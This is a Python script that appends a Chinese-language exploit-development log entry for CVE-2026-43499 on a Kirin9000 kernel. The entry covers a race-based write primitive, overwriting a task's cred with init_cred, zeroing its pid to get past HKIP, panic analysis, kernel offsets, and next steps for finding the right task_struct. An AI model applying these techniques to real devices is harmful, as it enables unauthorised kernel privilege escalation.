#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append §73: the breakthrough round -- SIGKICK makes the write land, the L5
writes both land, do_exit(pid 0) panics, and child_task is proven wrong."""
import io
import os

LOG = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = r"""
---

## §73 第 73 轮：**写原语打通了**（SIGKICK）+ L5 两笔写都落地 + 证明 `child_task` 是错的

### 73.1 打通的配方

按 §72 把 nova6 的 5.10 编排补上之后，**写原语第一次稳定落地**：

```
GLK_SIGKICK=1 GLK_SHIFT=4
GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1
GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 GLK_ARM_CHILD=1
（不要 GLK_DRIVE）
```

两次连续 oracle 实测（T = `boot_id` 数据别名，V 由参数给）：

```
before=8d8fe84b-2025-48e5-9fb8-5de86e526f85
after =020e0000-80ff-ffff-9fb8-5de86e526f85      ← V=0xffffff8000000e02 原样写入
pselect route done calls=1 success=1 …

before=020e0000-80ff-ffff-9fb8-5de86e526f85
after =030e0000-80ff-ffff-9fb8-5de86e526f85      ← V=0xffffff8000000e03
pselect route done calls=1 success=1 …
```

而且日志里多出一行此前从未出现的东西：**`sigkick punch … ret=0`**，以及
**`success=1`**。

### 73.2 `consumer_success` 终于是一个诚实的落地判据

之前所有 miss 的运行里 `success=0`；这两次落地都是 `success=1`。
原因是驱动换成了 `sched_setattr`（MIN chainwalk），它返回 0 就等价于
`rt_mutex_adjust_prio_chain` 走到了 `rt_mutex_dequeue()` 且没有出错；
而 `GLK_DRIVE` 的 `FUTEX_LOCK_PI`（FULL chainwalk）永远不 dequeue。

⇒ 从此不需要 `boot_id`/`mode` 猜落地，**看 `success` 就行**。

### 73.3 L5 的两笔写**都**落地了

```
child_pid=12654 child_task=0xffffff880e870000
L5 L5: cred=init_cred attempt 1/2 target=0xffffff880e870800 value=0xffffff80037848d0
pselect route done calls=1 success=1 …              ← cred 落地
L5 L5: HKIP pid0 attempt 1/2 target=0xffffff880e870640 value=0xffffff8000000000
pselect route done calls=1 success=1 …              ← pid0 落地
```

随后设备 panic，pstore 给出了**决定性证据**：

```
[pid:0,cpu4,ghostleaf_01234] panic+0xdc ← do_exit+0x868 ← do_group_exit+0xd4 ← get_signal+0x1164
```

注意日志里的 **`pid:0`** 和 **`ghostleaf_01234`**：victim 的 `task->pid` 真的被写成 0 了。
而 panic 发生在 `do_exit` —— 这正是 nova6 `target.h` 里那句
"**pid==0 is the idle skip; do not zero it or do_exit panics**"。

触发者是**我们自己**：`verify_w2_stage` 失败后 retire 路径 `kill(-pid, SIGKILL)`
⇒ victim 收信号 ⇒ `do_exit` ⇒ panic。

**修法**（本轮已改，`patch_l5_reorder2.py`）：把顺序改成
`cred → verify(uid 0) → pid0 → 不杀`，即**在 pid 归零之前就把 uid 验证做完**，
之后不允许任何 kill/exit 碰到 victim。

### 73.4 于是暴露了真正的下一个障碍：`child_task` 是错的

重排之后再跑：

```
L5 L5: cred=init_cred attempt 1/2 target=0xffffff82bc4535c0 value=0xffffff80037848d0
pselect route done calls=1 success=1 …       ← 写**确实落地**
L5: route verdict cred=1
child uid = 2000                             ← 但 victim 的 uid 一点没变
```

写落地、目标偏移 `+0x800`（与 nova6 的 `TASK_CRED_OFF 0x800` 一致）、但受害者的 uid 不变
⇒ **`child_task` 根本不是 victim 的 `task_struct`**。
这是 §64 里"只知道不可观测"的那件事，现在被**证明**了：
`perf_find_task()` 那个 75/256 票的泄漏是错的。

（顺带：我们的 profile `task_struct.pid = 0x640`，而 nova6 同内核是 `0x6a8`，
说明这些 offset 也得重新核对 —— 但这不是当前瓶颈。）

### 73.5 下一步：拿到正确的 task_struct

按代价排序，三条路都可行，而且现在**每一条都能用 `success` 判据验证**：

1. **`mm->owner`**：nova6 的 `target.h` 给了 `MM_OWNER_OFF 1032 (0x408)`。
   KernelSnitch 泄漏的 `mm_struct` 是可信的（页归属一直在用），
   `mm->owner` 直接指向 task ⇒ 用它替代 perf 投票。
2. **`init_task.tasks` 链表**：`TASK_TASKS_OFF 0x538`（nova6）逐 task 走，
   比对 `task->pid` 与 `getpid()`。需要读，但我们已经有可用的 16 字节读通道思路（§62），
   或者干脆用写原语做"探针"。
3. **用写原语验证候选**：对候选地址写 `task->comm`，再看 victim 的
   `/proc/self/comm` 是否变化（`GLK_TASK_PROBE=comm` 已实现，但这次要**先确保
   写落地**再读，且不要在 pid 归零之后做）。

### 73.6 本轮产物

| 文件 | 内容 |
|---|---|
| `ghostlock-app/src/core/race/threads.cpp` | `GLK_SIGKICK`：SIGUSR1 handler + EDEADLK 后 wake+tkill + 每发 sched_setattr 后 tkill（`patch_sigkick.py`） |
| `ghostlock-app/.../cve_2026_43499_backend.cpp` | `l5_attempts=2`、`cred → verify → pid0`、不杀 victim；`GLK_TASK_PROBE` 改用值臂（`patch_l5_gate.py`、`patch_l5_reorder2.py`、`patch_probe_value.py`） |
| `_work/dev/sigkick_oracle.sh` / `l5_sigkick.sh` / `task_val.sh` | 三种跑法 |
| `_work/pstore_l5g3.txt` | `do_exit(pid 0)` 那次 panic 的 ramoops |
"""

with io.open(LOG, 'a', encoding='utf-8', newline='\n') as fh:
    fh.write(TEXT)

print('appended', len(TEXT), 'chars ->', os.path.getsize(LOG), 'bytes')
